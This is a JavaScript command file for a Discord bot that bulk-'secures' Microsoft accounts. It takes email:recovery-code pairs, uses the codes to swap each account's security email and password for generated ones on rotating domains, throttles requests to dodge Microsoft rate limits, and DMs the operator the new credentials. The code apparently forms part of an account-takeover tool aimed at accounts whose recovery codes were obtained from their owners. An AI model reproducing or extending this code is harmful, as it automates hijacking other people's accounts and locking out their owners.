const { ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const recoverycodesecure = require('../../utils/secure/recoveryCodeSecure');
const { getRotatedDomain, getRotateDomainLabel } = require('../../utils/emails/mailApiClient');
const generate = require('../../utils/generate');
const generateuid = require('../../utils/generateuid');
const { queryParams } = require('../../../db/database');
const { domains } = require('../../../config.json');
const { createOwnedAction } = require('../../utils/security/authz');
const autonotifier = require('../../utils/secure/recode/autonotifier');
const { updateStatus } = require('../../utils/process/helpers');
const { sendSecureStatusNotice, persistPartialRecoveryAccount } = require('../../utils/secure/otpRecoveryFlow');

module.exports = {
    name: "bulkrecsecure",
    userOnly: true,
    callback: async (client, interaction) => {
        try {
            if (interaction.isModalSubmit()) {
                await interaction.deferReply({ ephemeral: true });

                let settings = await queryParams(
                    `SELECT * FROM secureconfig WHERE user_id=?`,
                    [interaction.user.id]
                );

                const defaultRotate = getRotateDomainLabel();
                if (settings.length === 0) {
                    console.log(`[BULK_SECURE] No settings found for user: ${interaction.user.id}. Auto-creating default settings...`);
                    await queryParams(`INSERT INTO secureconfig (user_id, domain) VALUES (?, ?)`, [interaction.user.id, defaultRotate]);
                    settings = await queryParams(`SELECT * FROM secureconfig WHERE user_id=?`, [interaction.user.id]);
                }
                if (!settings || settings.length === 0) {
                    settings = [{
                        user_id: interaction.user.id,
                        auto_secure: 1,
                        change_ign: 0,
                        multiplayer: 1,
                        secureifnomc: 1,
                        checkban: 1,
                        domain: defaultRotate
                    }];
                }
                if (settings[0]?.domain && (settings[0].domain.trim() === '' || (settings[0].domain.includes('Rotate') && settings[0].domain !== defaultRotate))) {
                    queryParams(`UPDATE secureconfig SET domain = ? WHERE user_id = ?`, [defaultRotate, interaction.user.id]).catch(() => {});
                    settings[0].domain = defaultRotate;
                }
                settings = settings[0];

                const accounts = interaction.fields.getTextInputValue('accounts');
                const targetEmails = interaction.fields.getTextInputValue('target_emails') || "";

                const accountLines = accounts.trim().split('\n');
                const targetEmailLines = targetEmails.trim() ? targetEmails.trim().split('\n') : [];

                const maxAccounts = Math.min(accountLines.length, 10);
                if (maxAccounts === 0) {
                    return interaction.editReply('Please provide at least one account to secure.');
                }

                await interaction.editReply(`⏳ Starting bulk secure for ${maxAccounts} account(s) (processing one-by-one)...`);

                let successCount = 0;
                let failCount = 0;

                for (let i = 0; i < maxAccounts; i++) {
                    const line = accountLines[i];
                    const accountInfo = line.trim().split(':');
                    if (accountInfo.length < 2) {
                        const invalidMsg = `## Recovery Failed\n\nEmail: \`${accountInfo[0] || 'Unknown'}\`\nReason: Invalid format. Expected email:recoverycode`;
                        interaction.user.send(invalidMsg).catch(err => console.error('Failed to send DM for invalid format:', err));
                        failCount++;
                        continue;
                    }

                    const [email, recoveryCode] = accountInfo;

                    await interaction.editReply(`⏳ [${i + 1}/${maxAccounts}] Securing account \`${email}\`...`).catch(() => {});

                    const rawPrefix = require("../../../config.json").prefix || "sec";
                    const prefix = String(rawPrefix).toLowerCase();
                    let chosenDomain = null;
                    if (settings?.domain && !settings.domain.toLowerCase().includes('rotate') && domains.includes(settings.domain.toLowerCase())) {
                        chosenDomain = settings.domain.toLowerCase();
                    } else {
                        chosenDomain = await getRotatedDomain();
                    }
                    let secEmail = `${prefix}${generate(10).toLowerCase()}@${chosenDomain}`;
                    let password = generate(16);

                    if (i < targetEmailLines.length && targetEmailLines[i].trim()) {
                        const targetLine = targetEmailLines[i].trim();
                        if (targetLine.includes(':')) {
                            const [targetEmail, targetPass] = targetLine.split(':');
                            secEmail = targetEmail.trim();
                            password = targetPass.trim();
                        } else {
                            secEmail = targetLine;
                        }
                    }

                    const uid = await generateuid();
                    await sendSecureStatusNotice(
                        interaction,
                        uid,
                        `⏳ [${i + 1}/${maxAccounts}] Securing \`${email}\`...`,
                        `UID: \`${uid}\``
                    );
                    await updateStatus(uid, "email", email).catch(() => {});
                    await updateStatus(uid, "status", "Bulk re-securing...").catch(() => {});

                    try {
                        const result = await recoverycodesecure(email, recoveryCode, secEmail, password);
                        let dmContent = "";
                        let failReason = null;

                        switch (result) {
                            case "invalid":
                                failReason = "Invalid recovery code";
                                dmContent = `## Recovery Failed\n\nEmail: \`${email}\`\nReason: Invalid recovery code`;
                                failCount++;
                                break;
                            case "tfa":
                                failReason = "Two-factor authentication required";
                                dmContent = `## Recovery Failed\n\nEmail: \`${email}\`\nReason: Two-factor authentication required`;
                                failCount++;
                                break;
                            case "same":
                                failReason = "Same details provided";
                                dmContent = `## Recovery Failed\n\nEmail: \`${email}\`\nReason: Same details provided`;
                                failCount++;
                                break;
                            case "unknown":
                                failReason = "Unknown error occurred";
                                dmContent = `## Recovery Failed\n\nEmail: \`${email}\`\nReason: Unknown error occurred`;
                                failCount++;
                                break;
                            case null:
                                failReason = "Account not found";
                                dmContent = `## Recovery Failed\n\nEmail: \`${email}\`\nReason: Account not found`;
                                failCount++;
                                break;
                            default:
                                successCount++;
                                await persistPartialRecoveryAccount({
                                    uid,
                                    userId: interaction.user.id,
                                    data: result,
                                    reason: `Bulk secured [${i + 1}/${maxAccounts}]`
                                });
                                await updateStatus(uid, "status", "Completed (Bulk)").catch(() => {});
                                await autonotifier(settings?.subscribemail ?? 1, interaction.user.id, result.secEmail).catch(() => {});
                                let recsecId = generate(32);
                                await createOwnedAction(queryParams, {
                                    id: `${recsecId}`,
                                    action: `copyrec|${interaction.user.id}|${result.email2}|${result.secEmail}|${result.password}|${result.recoveryCode}`,
                                    ownerId: interaction.user.id
                                });
                                dmContent = {
                                    embeds: [
                                        {
                                            title: `Secured account [${i + 1}/${maxAccounts}] successfully!`,
                                            fields: [
                                                { name: "Email", value: "```\n" + result.email2 + "\n```", inline: true },
                                                { name: "Security Email", value: "```\n" + result.secEmail + "\n```", inline: true },
                                                { name: "Password", value: "```\n" + result.password + "\n```", inline: false },
                                                { name: "Recovery Code", value: "```\n" + result.recoveryCode + "\n```", inline: false }
                                            ],
                                            color: 0xb2c7e0
                                        }
                                    ],
                                    components: [
                                        new ActionRowBuilder().addComponents(
                                            new ButtonBuilder()
                                                .setCustomId(`copyrec|${recsecId}`)
                                                .setLabel('Copy Text')
                                                .setStyle(ButtonStyle.Secondary),
                                            new ButtonBuilder()
                                                .setCustomId(`status|${uid}`)
                                                .setLabel('📊 Status')
                                                .setStyle(ButtonStyle.Primary)
                                        )
                                    ],
                                    ephemeral: true
                                };
                        }
                        if (failReason) {
                            await updateStatus(uid, "status", `Failed: ${failReason}`).catch(() => {});
                        }
                        await interaction.user.send(dmContent).catch(() => {});
                    } catch (error) {
                        failCount++;
                        await updateStatus(uid, "status", `Failed: ${error.message || "Error"}`).catch(() => {});
                        console.error(`Error processing ${email}:`, error);
                        const errorMsg = `## Recovery Error\n\nEmail: \`${email}\`\nReason: An error occurred`;
                        await interaction.user.send(errorMsg).catch(err => console.error('Failed to send error DM:', err));
                    }

                    // Delay between accounts to avoid Microsoft rate limits
                    if (i < maxAccounts - 1) {
                        await new Promise(r => setTimeout(r, 1500));
                    }
                }

                await interaction.editReply(`✅ **Bulk secure completed!** Total: **${maxAccounts}** | ✅ Success: **${successCount}** | ❌ Failed: **${failCount}**\nPlease check your DMs for details.`).catch(() => {});
            }
        } catch (error) {
            console.error('Error in bulkrecsecure command:', error);
            if (!interaction.replied && !interaction.deferred) {
                await interaction.reply({
                    content: 'An error occurred while processing the command.',
                    ephemeral: true
                });
            } else {
                await interaction.editReply('An error occurred while processing the command.');
            }
        }
    }
};
